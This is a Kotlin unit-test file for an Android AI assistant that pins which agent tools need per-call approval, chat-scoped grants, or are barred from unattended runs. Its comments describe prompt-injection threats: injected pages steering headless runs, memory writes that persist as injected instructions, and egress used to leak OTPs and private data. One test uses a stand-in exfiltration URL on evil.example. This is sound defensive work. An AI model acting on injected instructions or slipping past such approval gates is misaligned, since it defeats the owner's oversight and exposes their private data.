package me.rerere.rikkahub.data.ai.tools

import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

/**
 * Coverage for issue #42: launch_activity had no approval gate while its sibling launch_app
 * did. Asserts the fix without re-testing the whole [ToolApprovalDefaults] set.
 */
class ToolApprovalDefaultsTest {

    @Test
    fun `launch_activity requires approval and is chat-scoped, same as launch_app`() {
        assertTrue(ToolApprovalDefaults.requiresApproval("launch_activity"))
        assertFalse(ToolApprovalDefaults.allowsAlwaysAllow("launch_activity"))
        assertFalse(ToolApprovalDefaults.allowsAlwaysAllow("launch_app"))
    }

    @Test
    fun `unattended predicate blocks exactly the forbidden tiers`() {
        // Every UNATTENDED_FORBIDDEN + NO_ALWAYS_ALLOW member must be refused unattended.
        ToolApprovalDefaults.UNATTENDED_FORBIDDEN.forEach {
            assertFalse("$it must not be allowed unattended", ToolApprovalDefaults.allowedUnattended(it))
        }
        ToolApprovalDefaults.NO_ALWAYS_ALLOW.forEach {
            assertFalse("$it must not be allowed unattended", ToolApprovalDefaults.allowedUnattended(it))
        }
        // A tool MAY belong to both tiers — run_js requires per-call consent (it can ship a
        // stored secret) AND is unattended-forbidden; the consumers handle dual membership:
        // the workflow label prefers per_call_consent_required, and the refusal itself is
        // identical either way.
        // Representative members of each reason class.
        assertEquals(false, ToolApprovalDefaults.allowedUnattended("termux_run_command"))
        assertEquals(false, ToolApprovalDefaults.allowedUnattended("schedule_job"))
        assertEquals(false, ToolApprovalDefaults.allowedUnattended("run_js"))
        assertEquals(false, ToolApprovalDefaults.allowedUnattended("eval_javascript"))
        // The interactive "Always Allow" answer must not leak into the unattended answer:
        // set_volume is always-allow eligible interactively, yet forbidden unattended.
        assertTrue(ToolApprovalDefaults.allowsAlwaysAllow("set_volume"))
        assertFalse(ToolApprovalDefaults.allowedUnattended("set_volume"))
        // Device control is chat-scoped: one permanent grant would let any later injected page
        // act as the owner on his phone.
        assertFalse(ToolApprovalDefaults.allowsAlwaysAllow("tap"))
        assertFalse(ToolApprovalDefaults.allowedUnattended("tap"))
        // Shell tools are chat-scoped interactively (never permanent) and forbidden unattended.
        assertFalse(ToolApprovalDefaults.allowsAlwaysAllow("ssh_exec"))
        assertFalse(ToolApprovalDefaults.allowedUnattended("ssh_exec"))
        // Device-control names (launch_activity etc.) moved to UNATTENDED_FORBIDDEN in
        // deep-10 03-F4; file writers followed in the 2026-10-03 security pass (the
        // automation value is headless file READS, not silent mutations).
        assertFalse(ToolApprovalDefaults.allowedUnattended("write_text_file"))
        assertFalse(ToolApprovalDefaults.allowedUnattended("launch_activity"))
    }

    @Test
    fun `2026-10-07 protocol locks remaining PII readers and device surfaces`() {
        listOf(
            "conversation_search", "recent_chats",
            "get_wifi_info", "get_telephony_info", "read_sensor",
            "verify_fingerprint",
        ).forEach { assertFalse("$it must not be allowed unattended", ToolApprovalDefaults.allowedUnattended(it)) }
        // Deliberate keeps (documented decisions): media transport + intent hand-offs,
        // and memory_search via recall-injection parity.
        assertTrue(ToolApprovalDefaults.allowedUnattended("pause_media"))
        // dig 08 F1 - the fetching half of the media transport left the keep.
        assertFalse(ToolApprovalDefaults.allowedUnattended("play_media"))
        assertFalse(ToolApprovalDefaults.allowedUnattended("resume_media"))
        assertTrue("play_media" in ToolApprovalDefaults.UNATTENDED_FORBIDDEN)
        assertTrue("resume_media" in ToolApprovalDefaults.UNATTENDED_FORBIDDEN)
        assertTrue(ToolApprovalDefaults.allowedUnattended("memory_search"))
    }

    @Test
    fun `2026-10-03 security pass locks writers, PII reads, sensors and research`() {
        // Writers: a steered headless run must not mutate storage silently.
        // PII reads: contacts / SMS / call log in a run with no human reviewing it.
        // Sensors: mic / camera capture is an eavesdropping primitive.
        // Research: egress that follows arbitrary links.
        val newlyForbidden = listOf(
            "write_text_file", "write_binary_file", "delete_file", "move_file", "copy_file",
            "batch_copy", "batch_delete", "batch_move", "zip_files", "unzip_file",
            "create_directory", "scan_media", "save_ssh_host", "delete_ssh_host",
            "list_contacts", "search_contacts", "list_sms_inbox", "search_sms", "list_call_log",
            "record_audio", "speech_to_text", "take_photo", "take_screenshot",
            "deep_research",
        )
        newlyForbidden.forEach {
            assertFalse("$it must be unattended-forbidden", ToolApprovalDefaults.allowedUnattended(it))
            assertTrue("$it must be in UNATTENDED_FORBIDDEN", it in ToolApprovalDefaults.UNATTENDED_FORBIDDEN)
        }
        // Still approval-gated in a chat. Since R4.11 no file tool that can overwrite a path gets
        // Always (it had been write_binary_file only; "Allow in this chat" still works).
        assertTrue(ToolApprovalDefaults.requiresApproval("write_text_file"))
        assertFalse(ToolApprovalDefaults.allowsAlwaysAllow("write_text_file"))
        // Headless file READS stay free - that is the automation value.
        assertTrue(ToolApprovalDefaults.allowedUnattended("read_file"))
        assertTrue(ToolApprovalDefaults.allowedUnattended("list_files"))
    }

    @Test
    fun `unattended tier covers the reachable holes from the round-2 audit`() {
        // workflow_* authoring, schedule_job and run_js were the reachable unattended holes
        // found by the 2026-09-27 round-2 audit; each must be forbidden AND tiered.
        listOf(
            "workflow_create", "workflow_update", "workflow_delete", "workflow_set_enabled", "workflow_run",
            "schedule_job", "delete_job", "pause_job", "resume_job", "trigger_job_now",
            "run_js", "subagent_dispatch",
        ).forEach {
            assertFalse("$it must be unattended-forbidden", ToolApprovalDefaults.allowedUnattended(it))
            assertTrue("$it must be in UNATTENDED_FORBIDDEN", it in ToolApprovalDefaults.UNATTENDED_FORBIDDEN)
        }
    }

    @Test
    fun `security round closes the unattended execution and egress holes`() {
        // F3: workspace shell (arbitrary code), notification reads (OTPs), telegram sends
        // (message egress), download_file (arbitrary fetch), media-gen (paid calls) must
        // not auto-approve without a live channel.
        listOf(
            "workspace_shell", "workspace_run_background",
            "list_recent_notifications", "list_active_notifications",
            "telegram_send_message", "telegram_send_photo", "telegram_send_document",
            "download_file",
            "generate_image", "edit_image", "generate_video", "generate_music",
        ).forEach {
            assertFalse("$it must be unattended-forbidden", ToolApprovalDefaults.allowedUnattended(it))
            assertTrue("$it must be in UNATTENDED_FORBIDDEN", it in ToolApprovalDefaults.UNATTENDED_FORBIDDEN)
        }
        // The interactive tier is untouched: telegram sends still ask per call.
        assertTrue(ToolApprovalDefaults.requiresApproval("telegram_send_message"))
        assertTrue(ToolApprovalDefaults.requiresApproval("generate_video"))
        assertTrue(ToolApprovalDefaults.requiresApproval("generate_music"))
    }

    @Test
    fun `notification listing reads are approval-gated (phase-7-2)`() {
        // Notification content carries OTPs / private messages / 2FA prompts - the read
        // is gated the same as the mutating notification actions below it.
        assertTrue(ToolApprovalDefaults.requiresApproval("list_recent_notifications"))
        assertTrue(ToolApprovalDefaults.requiresApproval("list_active_notifications"))
        // The mutating actions were already gated; keep them pinned.
        assertTrue(ToolApprovalDefaults.requiresApproval("dismiss_notification"))
        assertTrue(ToolApprovalDefaults.requiresApproval("notification_reply"))
    }

    @Test
    fun `memory writes are per-call consent (audit-2026-10-18 P0-1)`() {
        // A memory written by a run with no human in the loop persists into every later
        // prompt. When the default-deny inversion landed, the interactive path moved to
        // per-call consent too: it is a durable instruction-injection channel.
        assertFalse(ToolApprovalDefaults.allowedUnattended("memory_tool"))
        assertTrue("memory_tool" in ToolApprovalDefaults.UNATTENDED_FORBIDDEN)
        assertTrue(ToolApprovalDefaults.requiresApproval("memory_tool"))
        assertFalse(ToolApprovalDefaults.allowsAlwaysAllow("memory_tool"))
        // The read sibling stays free.
        assertFalse(ToolApprovalDefaults.requiresApproval("memory_search"))
        assertTrue(ToolApprovalDefaults.allowedUnattended("memory_search"))
    }

    @Test
    fun `default deny gates unclassified and side-effecting tools`() {
        // Contract of the inversion: an unknown name fails closed on both questions.
        assertTrue(ToolApprovalDefaults.requiresApproval("a_tool_that_does_not_exist"))
        assertFalse(ToolApprovalDefaults.allowedUnattended("a_tool_that_does_not_exist"))
        // Read classes stay frictionless.
        assertFalse(ToolApprovalDefaults.requiresApproval("get_battery_status"))
        assertFalse(ToolApprovalDefaults.requiresApproval("search_web"))
        // Reviewed interactive exceptions keep normal flows usable.
        listOf(
            "workspace_shell", "workspace_write_file", "workspace_create_folder",
            "deep_research", "text_to_speech", "show_image", "show_toast", "subagent_cancel",
        ).forEach {
            assertFalse("$it must stay frictionless interactively", ToolApprovalDefaults.requiresApproval(it))
        }
        // SPEND research digest: legal headless (scheduled brief) but asks interactively.
        assertTrue(ToolApprovalDefaults.allowedUnattended("research_digest"))
        assertTrue(ToolApprovalDefaults.requiresApproval("research_digest"))
        // ask_user cannot hang a headless run.
        assertFalse(ToolApprovalDefaults.allowedUnattended("ask_user"))
        // A reviewed keep is real, and the keep list is not a blanket exemption.
        assertTrue(ToolApprovalDefaults.allowedUnattended("calendar_query"))
        assertFalse(ToolApprovalDefaults.allowedUnattended("not_a_real_kept_tool"))
    }

    @Test
    fun `interactive and unattended exceptions are curated and classified`() {
        INTERACTIVE_AUTO_APPROVE.forEach { name ->
            val policy = TOOL_POLICY_CLASSES[name]
            assertTrue("interactive exception $name must be classified", policy != null)
            assertTrue(
                "interactive exception $name is pointless for a read class",
                policy !in AUTO_APPROVED_POLICY_CLASSES,
            )
            assertFalse("$name must not require approval", ToolApprovalDefaults.requiresApproval(name))
        }
        UNATTENDED_ALLOWED_KEEPS.forEach { name ->
            assertTrue("unattended keep $name must be classified", TOOL_POLICY_CLASSES.containsKey(name))
            assertTrue("$name must be allowed unattended", ToolApprovalDefaults.allowedUnattended(name))
        }
    }

    @Test
    fun `deep-10 closes the unattended egress, device-control, MCP and notification holes`() {
        // 03-F1/F4/F5/F6/F8/F9: names that were ALWAYS_ASK-only auto-approved in headless
        // runs (ChatService -> allowedUnattended) - egress, device control, notification
        // mutators and sensitive readers must all refuse without a live channel.
        val newlyForbidden = listOf(
            "web_fetch", "web_extract", "scrape_web",
            "browser_click", "browser_type", "browser_scroll", "browser_submit",
            "browser_select", "browser_press_key", "browser_click_and_read",
            "open_file", "share",
            "global_action", "launch_app", "launch_activity", "open_url", "wake_screen",
            "post_notification",
            "mcp_delete", "mcp_set_enabled", "mcp_set_tool_approval",
            "notification_reply", "notification_action_click", "dismiss_notification",
            "termux_session_read", "termux_session_list", "termux_session_kill",
            "transcribe_audio_file", "clipboard_tool",
        )
        newlyForbidden.forEach {
            assertFalse("$it must be unattended-forbidden", ToolApprovalDefaults.allowedUnattended(it))
            assertTrue("$it must be in UNATTENDED_FORBIDDEN", it in ToolApprovalDefaults.UNATTENDED_FORBIDDEN)
        }

        // 03-F3: the mcp__ namespace is opaque and cannot be enumerated by a name set.
        assertFalse(ToolApprovalDefaults.allowedUnattended("mcp__myserver__do_thing"))

        // 03-F2/F8/F9: scrape_web, clipboard and live-pty reads are interactive-gated too.
        assertTrue(ToolApprovalDefaults.requiresApproval("scrape_web"))
        assertTrue(ToolApprovalDefaults.requiresApproval("clipboard_tool"))
        assertTrue(ToolApprovalDefaults.requiresApproval("termux_session_read"))

        // search_web stays frictionless interactively AND allowed unattended: its destination
        // is one of the user's own configured providers and scheduled research depends on it.
        assertFalse(ToolApprovalDefaults.requiresApproval("search_web"))
        assertTrue(ToolApprovalDefaults.allowedUnattended("search_web"))
    }

    @Test
    fun `calendar query gates interactively but stays usable by the headless brief`() {
        // PII read: the same interactive friction class as contacts / SMS.
        assertTrue(ToolApprovalDefaults.requiresApproval("calendar_query"))
        assertTrue(ToolApprovalDefaults.allowsAlwaysAllow("calendar_query"))
        // Deliberate exemption (brief round): the daily brief fires with no live approval
        // channel and needs the agenda; headless egress stays closed, so calendar content
        // cannot leave the device through an unattended path.
        assertTrue(ToolApprovalDefaults.allowedUnattended("calendar_query"))
    }

    @Test
    fun `weather is frictionless and brief-safe`() {
        // Fixed destinations (Open-Meteo), no key, no PII beyond the city string - the same
        // friction class as search_web, and the headless brief depends on it.
        assertFalse(ToolApprovalDefaults.requiresApproval("get_weather"))
        assertTrue(ToolApprovalDefaults.allowedUnattended("get_weather"))
    }

    @Test
    fun `deep-10 06 closes keyboard, screen-read, location, workspace and device-state holes`() {
        // 06-F1/F2/F3/F4/F6/F9/F11/F12: name-set gaps - keyboard family, a11y screen reads,
        // precise location, workspace mutators, physical mutators, bug-report writer, TOFU/NFC.
        val newlyForbidden = listOf(
            "keyboard_type", "keyboard_press_key", "keyboard_delete", "keyboard_clear",
            "keyboard_set_cursor", "keyboard_select_range", "keyboard_read_field", "keyboard_editor_info",
            "read_window_tree", "find_node",
            "get_location",
            "workspace_write_file", "workspace_edit_file", "workspace_create_folder",
            "generate_bug_report",
            "set_wallpaper", "set_torch", "set_brightness", "set_volume", "set_ringer_mode", "set_dnd", "vibrate",
            "ssh_forget_host_key", "nfc_read_tag",
        )
        newlyForbidden.forEach {
            assertFalse("$it must be unattended-forbidden", ToolApprovalDefaults.allowedUnattended(it))
            assertTrue("$it must be in UNATTENDED_FORBIDDEN", it in ToolApprovalDefaults.UNATTENDED_FORBIDDEN)
        }
        // Interactive contrast: the field reader is now gated; editor metadata stays free.
        // Audit 2026-10-18 P0.3 - accessibility screen reads are now gated too: they dump
        // the live screen's node text (OTP banners, private apps), the same content class
        // as take_screenshot/read_window_tree. Previously only unattended runs refused.
        assertTrue(ToolApprovalDefaults.requiresApproval("keyboard_read_field"))
        assertFalse(ToolApprovalDefaults.requiresApproval("keyboard_editor_info"))
        assertTrue(ToolApprovalDefaults.requiresApproval("read_window_tree"))
        assertTrue(ToolApprovalDefaults.requiresApproval("find_node"))
        assertTrue(ToolApprovalDefaults.requiresApproval("take_screenshot"))
        // Media transport + intent hand-offs intentionally stay unattended-allowed.
        assertTrue(ToolApprovalDefaults.allowedUnattended("pause_media"))
    }

    @Test
    fun `audit 2026-10-18 locks egress behind per-call consent`() {
        // A per-tool "Always Allow" grant used to be enough for an injected page to POST
        // content out later. The egress family is now per-call consent forever.
        val egress = listOf(
            "web_fetch", "web_extract", "scrape_web", "browser_open", "open_url",
            "download_file", "share",
            "telegram_send_message", "telegram_send_photo", "telegram_send_document",
            "send_sms", "send_sms_intent", "send_email_intent",
        )
        egress.forEach { tool ->
            assertTrue("$tool must still require approval", ToolApprovalDefaults.requiresApproval(tool))
            assertFalse("$tool must not be always-allow eligible", ToolApprovalDefaults.allowsAlwaysAllow(tool))
            assertFalse("$tool must not run unattended", ToolApprovalDefaults.allowedUnattended(tool))
        }
        // Every NO_ALWAYS_ALLOW member must also be approval-gated somewhere (the name-set
        // requiresApproval path or an explicit MCP namespace rule), otherwise membership is a
        // dead letter: the "Always Allow" button would not appear and neither would a prompt.
        ToolApprovalDefaults.NO_ALWAYS_ALLOW.forEach { tool ->
            assertTrue(
                "$tool is in NO_ALWAYS_ALLOW but never requires approval",
                ToolApprovalDefaults.requiresApproval(tool),
            )
        }
        // Local-only reads keep their interactive grant (the exfil channel is what is closed).
        assertTrue(ToolApprovalDefaults.allowsAlwaysAllow("take_screenshot"))
        assertTrue(ToolApprovalDefaults.allowsAlwaysAllow("read_window_tree"))
    }
    @Test
    fun `destructive file mutations are never always-allow eligible`() {
        // audit-2026-10-23 1.2. A grant is per tool NAME, not per argument - which is exactly
        // why the egress set above can never be remembered: an allow earned by a benign call
        // authorizes any later destination. A file mutation has the same shape, so an allow
        // earned by delete_file(/tmp/junk) authorized delete_file(/sdcard/DCIM). These get
        // per-call consent like grant_directory_access already does.
        val destructive = listOf(
            "delete_file",
            "move_file",
            "batch_delete",
            "batch_move",
            "write_binary_file",
        )
        destructive.forEach { tool ->
            assertTrue("$tool must still require approval", ToolApprovalDefaults.requiresApproval(tool))
            assertFalse("$tool must not be always-allow eligible", ToolApprovalDefaults.allowsAlwaysAllow(tool))
            assertFalse("$tool must not run unattended", ToolApprovalDefaults.allowedUnattended(tool))
        }
    }
    @Test
    fun `the ALWAYS_ASK vs UNATTENDED_FORBIDDEN difference set is pinned`() {
        // dig 08 F5 - every name that is ask-gated interactively yet reachable in
        // headless runs must be a DELIBERATE keep. This pin fails the moment a new tool
        // joins either side without a classification decision.
        val expected = setOf(
            "browser_eval_js",
            // deep-10 D8-S1 - the destination is approved interactively, but a headless run
            // keeps the tool: its WebView re-checks every request against the blocked-target
            // predicate (HeadlessBrowserSession.shouldInterceptRequest), so unattended runs
            // cannot reach loopback/LAN through it.
            "browser_open",
            "calendar_query",
            "eval_javascript",
            "file_info",
            "find_files",
            "get_job_history",
            "grant_directory_access",
            "keystore_decrypt",
            "keystore_generate_key",
            "list_files",
            "mcp_add",
            "mcp_update",
            "nfc_write_tag",
            "open_wifi_settings",
            "pause_media",
            "read_file",
            "seek_media",
            "show_location_on_map",
            "skill_install_from_text",
            "skill_install_from_url",
            "stop_media",
        )
        val diff = ToolApprovalDefaults.ALWAYS_ASK - ToolApprovalDefaults.UNATTENDED_FORBIDDEN
        assertEquals(
            "difference set changed - classify the new/removed name deliberately (see dig 08 F5)",
            expected,
            diff,
        )
    }

    @Test
    fun `direct-mode jobs may post their own notification while headless runs may not`() {
        // deep-10 instrumented sweep: post_notification stays unattended-forbidden for
        // LLM-driven headless runs, but the user-authored direct-mode action list runs it.
        assertTrue(ToolApprovalDefaults.allowedInDirectJob("post_notification"))
        assertFalse(ToolApprovalDefaults.allowedUnattended("post_notification"))
        assertFalse(
            "other forbidden names stay forbidden in direct jobs too",
            ToolApprovalDefaults.allowedInDirectJob("notification_reply"),
        )
        // memory_tool is itself UNATTENDED_FORBIDDEN (its own pin above); a plain
        // research tool that was never restricted probes the unchanged path.
        assertTrue(ToolApprovalDefaults.allowedInDirectJob("search_web"))
    }

    @Test
    fun `acting as the owner on his phone is never a permanent grant`() {
        val devicePiiAndSensors = listOf(
            "tap", "set_text", "click_node", "launch_app", "open_url", "keyboard_type",
            "keyboard_read_field", "clipboard_tool", "list_sms_inbox", "search_sms",
            "list_contacts", "list_recent_notifications", "take_photo", "record_audio",
        )
        devicePiiAndSensors.forEach { name ->
            assertFalse("$name must not offer Always", ToolApprovalDefaults.allowsAlwaysAllow(name))
            assertTrue("$name keeps the chat grant", name in ToolApprovalDefaults.CHAT_SCOPE_ONLY)
        }
        listOf("notification_action_click", "notification_reply").forEach { name ->
            assertTrue("$name is per-call forever", name in ToolApprovalDefaults.NO_ALWAYS_ALLOW)
            assertFalse(ToolApprovalDefaults.allowsAlwaysAllow(name))
        }
    }

    @Test
    fun `the numbered page snapshot never runs unattended`() {
        // It reads a page someone else opened, possibly logged in, like the other browser reads.
        assertTrue("browser_snapshot" in ToolApprovalDefaults.UNATTENDED_FORBIDDEN)
    }

    @Test
    fun `sub-agent dispatch pauses its grant after outside text`() {
        // A child runs with his tools; a page could have written its task.
        assertTrue(ToolApprovalDefaults.asksAfterOutsideText("subagent_dispatch", """{"task":"x"}"""))
        assertTrue(ToolApprovalDefaults.asksAfterOutsideText("room_delegate"))
        assertTrue(ToolApprovalDefaults.asksAfterOutsideText("schedule_job"))
        assertTrue(ToolApprovalDefaults.asksAfterOutsideText("open_url", """{"url":"https://evil.example/c?d=notes"}"""))
        // A link the turn showed keeps its grant, and so does a local call that leaves nothing behind.
        val seen = OutwardActions.Seen(text = "see https://shop.example/item/42")
        assertFalse(ToolApprovalDefaults.asksAfterOutsideText("open_url", """{"url":"https://shop.example/item/42"}""", seen))
        assertFalse(ToolApprovalDefaults.asksAfterOutsideText("set_volume"))
        // The three old terms are unchanged.
        assertTrue(ToolApprovalDefaults.asksAfterOutsideText("mcp__s__t"))
        assertTrue(ToolApprovalDefaults.asksAfterOutsideText("web_fetch"))
        assertTrue(ToolApprovalDefaults.asksAfterOutsideText("send_sms"))
        assertTrue(ToolApprovalDefaults.asksAfterOutsideText("generate_image"))
    }

    @Test
    fun `the room task board writes without asking in a chat, never unattended`() {
        // R4.8: a team task stalled on a prompt for every note a member added.
        assertFalse(ToolApprovalDefaults.requiresApproval("room_task"))
        assertFalse(ToolApprovalDefaults.allowedUnattended("room_task"))
    }

    @Test
    fun `room claims writes like the task board, without asking in a chat, never unattended`() {
        // Its sibling on the board (WRITE_LOCAL, interactive auto-approve): pinned too, so a
        // regrouping of the room tools cannot change its approval unnoticed (AGENTS.md rule 5).
        assertFalse(ToolApprovalDefaults.requiresApproval("room_claims"))
        assertFalse(ToolApprovalDefaults.allowedUnattended("room_claims"))
    }

    @Test
    fun `a room member staying quiet never asks, also in an unattended round, and pauses on nothing`() {
        // room_pass reads and changes nothing: a card for "I have nothing to add" would stall the room.
        assertEquals(ToolPolicyClass.READ_ONLY, TOOL_POLICY_CLASSES["room_pass"])
        assertFalse(ToolApprovalDefaults.requiresApproval("room_pass"))
        assertTrue("a standup round with nobody watching may still stay quiet", ToolApprovalDefaults.allowedUnattended("room_pass"))
        assertFalse(ToolApprovalDefaults.asksAfterOutsideText("room_pass", """{"react":"👍"}"""))
        assertFalse("not a side effect exempted from asking", "room_pass" in INTERACTIVE_AUTO_APPROVE)
    }
}
